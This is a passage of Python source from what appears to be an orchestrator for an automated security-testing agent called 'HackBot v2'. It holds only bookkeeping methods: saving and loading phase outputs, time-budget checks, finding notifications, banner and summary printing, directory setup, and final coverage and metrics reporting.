    def _save_phase_output(self, step_id: str, output: str):
        out_dir = Path(self.engagement_dir) / "work" / "phase_outputs"
        out_dir.mkdir(parents=True, exist_ok=True)
        (out_dir / f"{step_id}.txt").write_text(output or "")

    def _load_phase_outputs(self):
        out_dir = Path(self.engagement_dir) / "work" / "phase_outputs"
        if not out_dir.exists():
            return
        for f in out_dir.glob("*.txt"):
            self.phase_outputs[f.stem] = f.read_text()

    def _should_skip(self, step_id: str) -> bool:
        if step_id in self.phase_outputs and len(self.phase_outputs[step_id].strip()) > 10:
            return True
        return False

    def _time_check(self, step_name: str) -> bool:
        if not self.start_time:
            return True
        elapsed = time.time() - self.start_time
        budget = self.duration_hours * 3600

        if elapsed >= budget:
            console.print(f"\n[red]TIME'S UP — skipping {step_name}[/red]")
            return False

        pct = elapsed / budget * 100
        if pct >= 75:
            remaining = budget - elapsed
            console.print(
                f"  [yellow]Time warning: {pct:.0f}% elapsed, "
                f"{remaining/60:.0f}m remaining[/yellow]"
            )
        return True

    def _notify_findings(self, step_id: str, result: AgentResult):
        for f in result.findings:
            title = f.get("title", f.get("slug", "unknown"))
            self.notifier.notify_finding(self.target, {
                "title": title,
                "severity": f.get("severity", "medium"),
                "phase": step_id,
            })

    def _print_step_summary(self, step_name: str, result: AgentResult, phase_metrics):
        summary = phase_metrics.get_summary()
        console.print(
            f"\n  [cyan]{step_name} complete:[/cyan] "
            f"{summary['iterations']} iterations, "
            f"{summary['steps']} tool calls, "
            f"target-touch {summary['target_touch_ratio']:.0%}, "
            f"tokens: {summary['tokens_in']+summary['tokens_out']:,}"
        )
        if result.findings:
            console.print(f"  [green]Findings: {len(result.findings)}[/green]")

    def _print_banner(self):
        table = Table(show_header=False, box=None, padding=(0, 1))
        table.add_column(style="bold")
        table.add_column()
        for step in CHECKLIST:
            cond = step.get("conditional", "")
            suffix = f" (if {cond})" if cond else ""
            table.add_row(f"  {step['name']}", f"{step['skill'] or '-'}{suffix}")

        console.print(Panel(
            f"HackBot v2 — SMALL SCOPE\n\n"
            f"Target: {self.target}\n"
            f"Duration: {self.duration_hours}h\n"
            f"Steps: {len(CHECKLIST)}\n"
            f"Instructions: {self.instructions or 'None'}",
            border_style="bold cyan",
            width=70,
        ))
        console.print(table)

    def _setup_dirs(self):
        dirs = [
            "work", "work/phase_outputs", "leads", "gadgets",
            "findings", "candidates", "rejected", "reports", "memory",
        ]
        for d in dirs:
            (Path(self.engagement_dir) / d).mkdir(parents=True, exist_ok=True)

    def _finalize(self):
        self.metrics.save()
        summary = self.metrics.get_summary()

        self.memory.consolidate_from_run(self.phase_outputs)

        coverage_stats = self.coverage.get_coverage_stats()
        all_findings = self.evidence.list_all()

        console.print(Panel(
            f"SMALL SCOPE ENGAGEMENT COMPLETE\n\n"
            f"Duration: {summary['duration_human']}\n"
            f"Total steps: {summary['total_steps']}\n"
            f"Target-touch ratio: {summary['target_touch_ratio']:.0%}\n"
            f"Coverage: {coverage_stats['coverage_pct']}% "
            f"({coverage_stats['tested']}/{coverage_stats['total_cells']} cells)\n"
            f"Findings: {all_findings['count']}",
            border_style="bold green",
            width=70,
        ))

        self.notifier.notify_status(
            self.target, "complete",
            f"Small-scope engagement complete: {self.target}\n"
            f"Duration: {summary['duration_human']}\n"
            f"Coverage: {coverage_stats['coverage_pct']}%\n"
            f"Findings: {all_findings['count']}"
        )
